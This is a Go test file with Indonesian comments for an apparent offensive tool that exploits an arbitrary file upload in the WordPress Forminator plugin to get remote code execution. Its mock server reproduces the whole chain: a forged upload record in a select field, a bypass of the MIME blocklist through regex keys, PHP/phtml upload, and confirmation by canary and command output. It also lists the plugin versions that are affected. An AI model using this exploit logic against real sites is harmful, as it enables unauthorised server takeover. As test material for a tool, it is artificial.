package tools

// Test forminator_upload: fixture adalah "WordPress + Forminator mini" di
// atas httptest yang MEM-PARSE multipart, MEMVALIDASI bypass MIME dengan
// aturan yang sama dengan plugin (blocklist exact + key sebagai regex),
// MENULIS file dengan prefix acak, MENDAFTARKANNYA di media library, dan
// MENGEKSEKUSI blok PHP saat file diminta — bukan meng-echo payload.
// Negatif kunci: `.htaccess` aktif (file inert), verifikasi canary kedua
// gagal, source bocor tanpa eksekusi, dan varian bypass pertama ditolak.
//
// Yang dikunci: konfirmasi + verifikasi canary kedua, write_confirmed
// tidak pernah menjadi RCE, determinisme 12 run, cap >= pass penuh,
// validasi input, parser form, dan IPv6.

import (
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"regexp"
	"strings"
	"sync"
	"testing"

	"agent1337/internal/registry"
)

// ---------------------------------------------------------------------------
// Fixture: WordPress + Forminator mini
// ---------------------------------------------------------------------------

type forminatorTestConfig struct {
	formID        string // default "31"
	uploadField   string // default "upload-2"
	carrier       string // default "select-1"
	execEnabled   bool   // false = .htaccess SetProtect aktif → source, bukan eksekusi
	firstExecOnly bool   // hanya eksekusi PERTAMA menghasilkan output (verifikasi gagal)
	noNonce       bool   // halaman tanpa nonce → tool harus refresh via forminator_get_nonce
	noUpload      bool   // halaman tanpa field upload (form tidak cocok)
	rejectPHP     bool   // blocklist menolak ekstensi php (varian kedua harus dipakai)
	pageID        string // default "7"
	subdir        bool   // pasang <link rel="https://api.w.org/"> untuk instalasi subdirektori
	rawSource     bool   // sajikan SOURCE meski execEnabled
}

type forminatorTestMedia struct {
	canary string
	url    string
	body   string
}

type forminatorTestState struct {
	mu       sync.Mutex
	media    []forminatorTestMedia
	files    map[string]string // path → isi
	execs    int
	writes   int
	scalars  []string // nama field skalar yang diterima (harus tanpa carrier)
	nonceGet int
}

func forminatorTestHandler(cfg forminatorTestConfig, st *forminatorTestState) http.Handler {
	if cfg.formID == "" {
		cfg.formID = "31"
	}
	if cfg.uploadField == "" {
		cfg.uploadField = "upload-2"
	}
	if cfg.carrier == "" {
		cfg.carrier = "select-1"
	}
	if cfg.pageID == "" {
		cfg.pageID = "7"
	}
	root := "/"
	if cfg.subdir {
		root = "/blog/"
	}

	pageHTML := func() string {
		var b strings.Builder
		b.WriteString("<html><head>")
		if cfg.subdir {
			fmt.Fprintf(&b, `<link rel="https://api.w.org/" href="http://%s/blog/wp-json/" />`, "%HOST%")
		}
		b.WriteString(`<link rel="stylesheet" href="/wp-content/plugins/forminator/assets/style.css?ver=1.56.1" />`)
		b.WriteString("</head><body>")
		fmt.Fprintf(&b, `<form id="forminator-module-%s" data-form-id="%s">`, cfg.formID, cfg.formID)
		fmt.Fprintf(&b, `<input type="hidden" name="form_id" value="%s">`, cfg.formID)
		fmt.Fprintf(&b, `<input type="hidden" name="page_id" value="%s">`, cfg.pageID)
		if !cfg.noNonce {
			b.WriteString(`<input type="hidden" name="forminator_nonce" value="testnonce123">`)
		}
		b.WriteString(`<input type="hidden" name="render_id" value="0">`)
		b.WriteString(`<input type="text" name="name-1" value="">`)
		b.WriteString(`<input type="email" name="email-1" value="">`)
		fmt.Fprintf(&b, `<select name="%s"><option value="">Select</option><option value="one">One</option></select>`, cfg.carrier)
		if !cfg.noUpload {
			fmt.Fprintf(&b, `<div class="forminator-file-upload" data-element="%s"><input type="file" name="%s" id="forminator-field-%s" class="forminator-input-file"></div>`, cfg.uploadField, cfg.uploadField, cfg.uploadField)
		}
		b.WriteString(`<button type="submit">Send</button></form></body></html>`)
		return b.String()
	}

	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		host := r.Host

		// --- REST media -------------------------------------------------
		if r.Method == http.MethodGet && r.URL.Query().Get("rest_route") == "/wp/v2/media" {
			search := r.URL.Query().Get("search")
			st.mu.Lock()
			out := make([]forminatorMedia, 0, len(st.media))
			for _, m := range st.media {
				if search != "" && !strings.Contains(m.canary, search) && !strings.Contains(m.url, search) {
					continue
				}
				out = append(out, forminatorMedia{ID: len(out) + 1, SourceURL: "http://" + host + m.url})
			}
			st.mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(out)
			return
		}

		// --- file yang sudah ditulis ------------------------------------
		if r.Method == http.MethodGet && strings.HasPrefix(r.URL.Path, root+"wp-content/uploads/forminator/") {
			st.mu.Lock()
			body, ok := st.files[r.URL.Path]
			if ok && cfg.execEnabled && !cfg.rawSource {
				st.execs++
				if cfg.firstExecOnly && st.execs > 1 {
					// Eksekusi kedua tidak menghasilkan apa pun (mis. opcache
					// / race tulis); tool harus menolak mengonfirmasi.
					st.mu.Unlock()
					_, _ = io.WriteString(w, "no output")
					return
				}
			}
			st.mu.Unlock()
			if !ok {
				http.NotFound(w, r)
				return
			}
			if !cfg.execEnabled || cfg.rawSource {
				// .htaccess SetHandler none → file disajikan mentah.
				_, _ = io.WriteString(w, body)
				return
			}
			// Eksekusi blok PHP: canary + output recon tetap.
			canary := forminatorTestCanary(body)
			if canary == "" {
				_, _ = io.WriteString(w, "no output")
				return
			}
			_, _ = io.WriteString(w, canary+"\nuid=33(www-data) gid=33(www-data) groups=33(www-data)\n"+canary)
			return
		}

		// --- halaman form -----------------------------------------------
		if r.Method == http.MethodGet {
			w.Header().Set("Content-Type", "text/html")
			_, _ = io.WriteString(w, strings.ReplaceAll(pageHTML(), "%HOST%", host))
			return
		}

		if r.Method != http.MethodPost || !strings.HasSuffix(r.URL.Path, "/wp-admin/admin-ajax.php") {
			http.NotFound(w, r)
			return
		}

		// --- AJAX --------------------------------------------------------
		if err := r.ParseMultipartForm(8 << 20); err != nil {
			// fallback form-urlencoded
			_ = r.ParseForm()
		}
		action := r.FormValue("action")

		if action == forminatorNonceAction {
			st.mu.Lock()
			st.nonceGet++
			st.mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			_, _ = io.WriteString(w, `{"success":true,"data":"freshnonce456"}`)
			return
		}
		if action != forminatorSubmitAction {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusBadRequest)
			_, _ = io.WriteString(w, `{"success":false,"data":{"message":"bad action"}}`)
			return
		}

		carrier := cfg.carrier
		// Gate 1: record palsu harus membawa `return`.
		if r.FormValue(carrier+"[return]") == "" {
			w.Header().Set("Content-Type", "application/json")
			_, _ = io.WriteString(w, `{"success":false,"data":{"message":"record not forged"}}`)
			return
		}
		// Gate 2: skalar carrier tidak boleh ada (PHP akan meruntuhkan array).
		if _, ok := r.Form[carrier]; ok {
			st.mu.Lock()
			st.scalars = append(st.scalars, carrier)
			st.mu.Unlock()
		}
		forgedName := r.FormValue(carrier + "[name]")
		fieldType := r.FormValue(carrier + "[field_type]")
		if forgedName != cfg.uploadField || fieldType != "upload" {
			w.Header().Set("Content-Type", "application/json")
			_, _ = io.WriteString(w, `{"success":false,"data":{"message":"forged record incomplete"}}`)
			return
		}
		// Gate 3: has_upload — $_FILES[element_id] harus non-kosong.
		if r.MultipartForm == nil || len(r.MultipartForm.File[cfg.uploadField]) == 0 {
			w.Header().Set("Content-Type", "application/json")
			_, _ = io.WriteString(w, `{"success":false,"data":{"message":"no upload"}}`)
			return
		}

		// Bypass MIME: blocklist exact + key sebagai regex (perilaku plugin).
		addl := r.FormValue(carrier + "[field_array][additional-type]")
		useLib := r.FormValue(carrier + "[field_array][use_library]")
		fh := r.MultipartForm.File[cfg.uploadField][0]
		ext := strings.TrimPrefix(strings.ToLower(filepathExt(fh.Filename)), ".")
		if !forminatorTestMimeAllowed(addl, ext, cfg.rejectPHP) {
			w.Header().Set("Content-Type", "application/json")
			_, _ = io.WriteString(w, `{"success":false,"data":{"message":"Uploaded file extension is not allowed."}}`)
			return
		}

		f, err := fh.Open()
		if err != nil {
			w.WriteHeader(http.StatusInternalServerError)
			return
		}
		content, _ := io.ReadAll(io.LimitReader(f, 64<<10))
		f.Close()

		// Tulis dengan prefix acak 12 karakter (wp_generate_password).
		prefix := forminatorTestRand(6)
		fileName := prefix + "-" + fh.Filename
		filePath := root + "wp-content/uploads/forminator/" + cfg.formID + "_" + forminatorTestRand(10) + "/uploads/" + fileName
		st.mu.Lock()
		st.writes++
		st.files[filePath] = string(content)
		if useLib == "1" {
			st.media = append(st.media, forminatorTestMedia{
				canary: forminatorTestCanary(string(content)),
				url:    filePath,
				body:   string(content),
			})
		}
		st.mu.Unlock()

		// Jalur colliding-name: field asli juga memvalidasi MIME dan gagal,
		// jadi respons JSON tetap error walau file sudah tertulis.
		w.Header().Set("Content-Type", "application/json")
		_, _ = io.WriteString(w, `{"success":false,"data":{"success":false,"message":"Error saving form. Uploaded file extension is not allowed.","errors":[{"upload-2":"Uploaded file extension is not allowed."}]}}`)
	})
}

// forminatorTestMimeAllowed meniru forminator_allowed_mime_types() +
// wp_check_filetype(): key blocklist dibandingkan exact (case-insensitive),
// sedangkan key yang lolos dipakai sebagai regex terhadap ekstensi.
func forminatorTestMimeAllowed(additionalType, ext string, rejectPHP bool) bool {
	for _, part := range strings.Split(additionalType, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		key := part
		if i := strings.Index(part, "|"); i >= 0 {
			key = strings.TrimSpace(part[:i])
		}
		switch strings.ToLower(key) {
		case "php", "php3", "php4", "php5", "phtml":
			continue // blocklist exact
		}
		if rejectPHP && ext == "php" {
			continue
		}
		re, err := regexp.Compile("^" + key + "$")
		if err == nil && re.MatchString(ext) {
			return true
		}
	}
	return false
}

// forminatorTestCanary mengambil canary dari blok PHP yang ditulis tool.
func forminatorTestCanary(body string) string {
	m := regexp.MustCompile(`echo '([^']+)'`).FindStringSubmatch(body)
	if m == nil {
		return ""
	}
	return m[1]
}

func forminatorTestRand(n int) string {
	raw := make([]byte, n)
	_, _ = rand.Read(raw)
	return hex.EncodeToString(raw)
}

func filepathExt(name string) string {
	if i := strings.LastIndexByte(name, '.'); i >= 0 {
		return name[i:]
	}
	return ""
}

func newForminatorTestServer(t *testing.T, cfg forminatorTestConfig) (*httptest.Server, *forminatorTestState) {
	t.Helper()
	st := &forminatorTestState{files: map[string]string{}}
	srv := httptest.NewServer(forminatorTestHandler(cfg, st))
	t.Cleanup(srv.Close)
	return srv, st
}

func forminatorCounters(out registry.Output) map[string]int64 { return out.Summary.Counters }

func forminatorRows(em *collectEmitter, state string) int {
	n := 0
	for _, r := range em.rows {
		if r.State == state {
			n++
		}
	}
	return n
}

// ---------------------------------------------------------------------------
// Test
// ---------------------------------------------------------------------------

func TestForminatorConfirmed(t *testing.T) {
	srv, st := newForminatorTestServer(t, forminatorTestConfig{execEnabled: true})
	out, dir, em := exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
	c := forminatorCounters(out)
	if c["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (rows=%+v notes=%v)", c["confirmed"], em.rows, out.Summary.Notes)
	}
	// RCE mengeluarkan confirmed + cmd_output; write_confirmed adalah
	// status TERPISAH (tertulis tapi tidak dieksekusi), bukan counter ganda.
	if c["write_confirmed"] != 0 || c["cmd_output"] != 1 {
		t.Fatalf("counter = %v, ingin write_confirmed=0 cmd_output=1", c)
	}
	if forminatorRows(em, "confirmed") != 1 || forminatorRows(em, "cmd_output") != 1 {
		t.Fatalf("row state tidak lengkap: %+v", em.rows)
	}
	// Dua tulis: canary pertama + verifikasi.
	if st.writes != 2 {
		t.Errorf("writes = %d, ingin 2 (konfirmasi + verifikasi)", st.writes)
	}
	// Artefak jsonl tertulis.
	if _, err := os.ReadFile(dir + "/forminator_upload.jsonl"); err != nil {
		t.Errorf("artifact tidak tertulis: %v", err)
	}
}

func TestForminatorWriteOnlyWhenHtaccessActive(t *testing.T) {
	// .htaccess SetHandler none aktif: file tertulis tapi disajikan mentah.
	srv, _ := newForminatorTestServer(t, forminatorTestConfig{execEnabled: false})
	out, _, em := exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
	c := forminatorCounters(out)
	if c["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (file inert)", c["confirmed"])
	}
	if c["write_confirmed"] != 1 {
		t.Fatalf("write_confirmed = %d, ingin 1 (rows=%+v)", c["write_confirmed"], em.rows)
	}
	if forminatorRows(em, "confirmed") != 0 {
		t.Fatalf("row confirmed muncul padahal PHP tidak dieksekusi: %+v", em.rows)
	}
}

func TestForminatorSecondBypassVariant(t *testing.T) {
	// Varian pertama ditolak; varian phtml harus dipakai.
	srv, _ := newForminatorTestServer(t, forminatorTestConfig{execEnabled: true, rejectPHP: true})
	out, _, em := exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 lewat varian phtml (rows=%+v)", out.Summary.Counters["confirmed"], em.rows)
	}
	found := false
	for _, r := range em.rows {
		if r.State == "confirmed" && strings.Contains(r.Detail, ".phtml") {
			found = true
		}
	}
	if !found {
		t.Fatalf("tidak ada row confirmed untuk varian phtml: %+v", em.rows)
	}
}

func TestForminatorNoUploadFieldRejected(t *testing.T) {
	srv, st := newForminatorTestServer(t, forminatorTestConfig{execEnabled: true, noUpload: true})
	out, _, em := exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
	if out.Summary.Counters["errors"] != 1 {
		t.Fatalf("errors = %d, ingin 1 (rows=%+v)", out.Summary.Counters["errors"], em.rows)
	}
	if st.writes != 0 {
		t.Fatalf("writes = %d, ingin 0 (tidak boleh menulis tanpa field upload)", st.writes)
	}
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0", out.Summary.Counters["confirmed"])
	}
}

func TestForminatorNonceRefresh(t *testing.T) {
	srv, st := newForminatorTestServer(t, forminatorTestConfig{execEnabled: true, noNonce: true})
	out, _, em := exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
	if st.nonceGet != 1 {
		t.Errorf("nonce refresh = %d, ingin 1", st.nonceGet)
	}
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 setelah refresh nonce (rows=%+v)", out.Summary.Counters["confirmed"], em.rows)
	}
}

func TestForminatorCarrierNeverSentAsScalar(t *testing.T) {
	srv, st := newForminatorTestServer(t, forminatorTestConfig{execEnabled: true})
	exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
	if len(st.scalars) != 0 {
		t.Fatalf("carrier dikirim sebagai skalar %v — PHP akan meruntuhkan array dan eksploitasi gagal", st.scalars)
	}
}

func TestForminatorVerificationFailureNotConfirmed(t *testing.T) {
	// Hanya eksekusi pertama menghasilkan output → verifikasi canary kedua
	// gagal → write_confirmed, bukan RCE.
	srv, _ := newForminatorTestServer(t, forminatorTestConfig{execEnabled: true, firstExecOnly: true})
	out, _, em := exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
	c := forminatorCounters(out)
	if c["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (verifikasi gagal)", c["confirmed"])
	}
	if c["unverified_hits"] != 1 {
		t.Fatalf("unverified_hits = %d, ingin 1 (rows=%+v)", c["unverified_hits"], em.rows)
	}
	if c["write_confirmed"] != 1 {
		t.Fatalf("write_confirmed = %d, ingin 1", c["write_confirmed"])
	}
}

func TestForminatorSourceLeakRejected(t *testing.T) {
	// File disajikan sebagai SOURCE: memuat canary tapi bukan output.
	srv, _ := newForminatorTestServer(t, forminatorTestConfig{execEnabled: true, rawSource: true})
	out, _, em := exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
	if out.Summary.Counters["confirmed"] != 0 {
		t.Fatalf("confirmed = %d, ingin 0 (source bocor bukan eksekusi)", out.Summary.Counters["confirmed"])
	}
	if out.Summary.Counters["write_confirmed"] != 1 {
		t.Fatalf("write_confirmed = %d, ingin 1 (rows=%+v)", out.Summary.Counters["write_confirmed"], em.rows)
	}
}

func TestForminatorDeterministicAcrossRuns(t *testing.T) {
	srv, _ := newForminatorTestServer(t, forminatorTestConfig{execEnabled: true})
	var first map[string]int64
	for i := 0; i < 12; i++ {
		out, _, _ := exploitRun(t, ForminatorUpload(), map[string]any{"targets": srv.URL + "/?page_id=7"})
		c := forminatorCounters(out)
		if i == 0 {
			first = c
			continue
		}
		for _, k := range []string{"confirmed", "write_confirmed", "cmd_output", "unlocated", "errors"} {
			if c[k] != first[k] {
				t.Fatalf("run %d: %s = %d, ingin %d (determinisme)", i, k, c[k], first[k])
			}
		}
	}
	if first["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1", first["confirmed"])
	}
}

func TestForminatorCapCoversFullPass(t *testing.T) {
	// baseline + refresh nonce + varian 1 (POST+REST+exec) + varian 2 +
	// verifikasi (POST+REST+exec).
	full := 1 + 1 + 3 + 3 + 3
	if full > forminatorMaxReqPerTarget {
		t.Fatalf("pass penuh = %d request, cap %d", full, forminatorMaxReqPerTarget)
	}
}

func TestForminatorMissingTargetRejected(t *testing.T) {
	_, err := ForminatorUpload().Run(testCtx(), registry.Input{
		Params:  map[string]any{},
		Workdir: t.TempDir(),
	}, nopEmitter{})
	if err == nil || !strings.Contains(err.Error(), "targets kosong") {
		t.Errorf("err = %v, ingin penolakan target kosong", err)
	}
}

func TestForminatorIPv6Target(t *testing.T) {
	st := &forminatorTestState{files: map[string]string{}}
	l := startV6Server(t, forminatorTestHandler(forminatorTestConfig{execEnabled: true}, st))
	addr := l.Addr().String() // "[::1]:port"
	out, _, em := exploitRun(t, ForminatorUpload(), map[string]any{
		"targets": "http://" + addr + "/?page_id=7",
	})
	if out.Summary.Counters["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (HTTP di [::1]) rows=%+v", out.Summary.Counters["confirmed"], em.rows)
	}
}

func TestForminatorVersionAffectedRanges(t *testing.T) {
	cases := []struct {
		v    string
		want bool
	}{
		{"1.56.1", true},
		{"1.56.0", true},
		{"1.55.9", true},
		{"1.56.2", false},
		{"1.57.0", false},
		{"2.0.0", false},
		{"0.9.0", true},
	}
	for _, tc := range cases {
		v, ok := forminatorVersionFind("/wp-content/plugins/forminator/assets/x.js?ver=" + tc.v)
		if !ok {
			t.Fatalf("versi %s tidak terparse", tc.v)
		}
		if got := forminatorVersionAffected(v); got != tc.want {
			t.Errorf("%s: affected = %v, ingin %v", tc.v, got, tc.want)
		}
	}
}

func TestForminatorParseForm(t *testing.T) {
	html := `<html><head><link rel="https://api.w.org/" href="https://ex.test/blog/wp-json/" /></head><body>
<form data-form-id="42">
<input type="hidden" name="form_id" value="42">
<input type="hidden" name="page_id" value="9">
<input type="hidden" name="forminator_nonce" value="abc123">
<input type="text" name="name-1" value="">
<input type="email" name="email-1" value="">
<input type="checkbox" name="checkbox-1[]" value="one">
<select name="select-1"><option value="">Pick</option><option value="one">One</option></select>
<select name="select-2"><option value="two">Two</option></select>
<input type="file" name="upload-2" id="f">
</form></body></html>`
	f := forminatorParseForm(html)
	if f.formID != "42" || f.pageID != "9" || f.nonce != "abc123" {
		t.Fatalf("form = %+v", f)
	}
	if f.upload != "upload-2" || f.carrier != "select-1" {
		t.Fatalf("upload/carrier = %q/%q", f.upload, f.carrier)
	}
	if f.fields["name-1"] != "agent1337" || f.fields["email-1"] != "agent1337@example.com" {
		t.Fatalf("fields = %v", f.fields)
	}
	// Carrier TIDAK boleh masuk fields (dikirim sebagai array, bukan
	// skalar); select lain wajib terisi supaya validasi form tidak
	// menggugurkan submission sebelum process_uploads().
	if _, ok := f.fields["select-1"]; ok {
		t.Fatalf("carrier masuk fields: %v", f.fields)
	}
	if f.fields["select-2"] != "two" {
		t.Fatalf("select biasa harus terisi: %v", f.fields)
	}
	root, ajax := forminatorEndpoints("https://ex.test/blog/contact/", html)
	if root != "https://ex.test/blog/" || ajax != "https://ex.test/blog/wp-admin/admin-ajax.php" {
		t.Fatalf("endpoints = %q / %q", root, ajax)
	}
}

func TestForminatorMultifileFieldNameNormalised(t *testing.T) {
	f := forminatorParseForm(`<input type="file" name="upload-3[]"><select name="select-1"><option value="a">a</option></select>`)
	if f.upload != "upload-3" {
		t.Fatalf("upload = %q, ingin upload-3 (tanpa [])", f.upload)
	}
}

func TestForminatorEndpointsFallback(t *testing.T) {
	root, ajax := forminatorEndpoints("http://host.test/?page_id=7", "<html></html>")
	if root != "http://host.test/" || ajax != "http://host.test/wp-admin/admin-ajax.php" {
		t.Fatalf("fallback = %q / %q", root, ajax)
	}
}
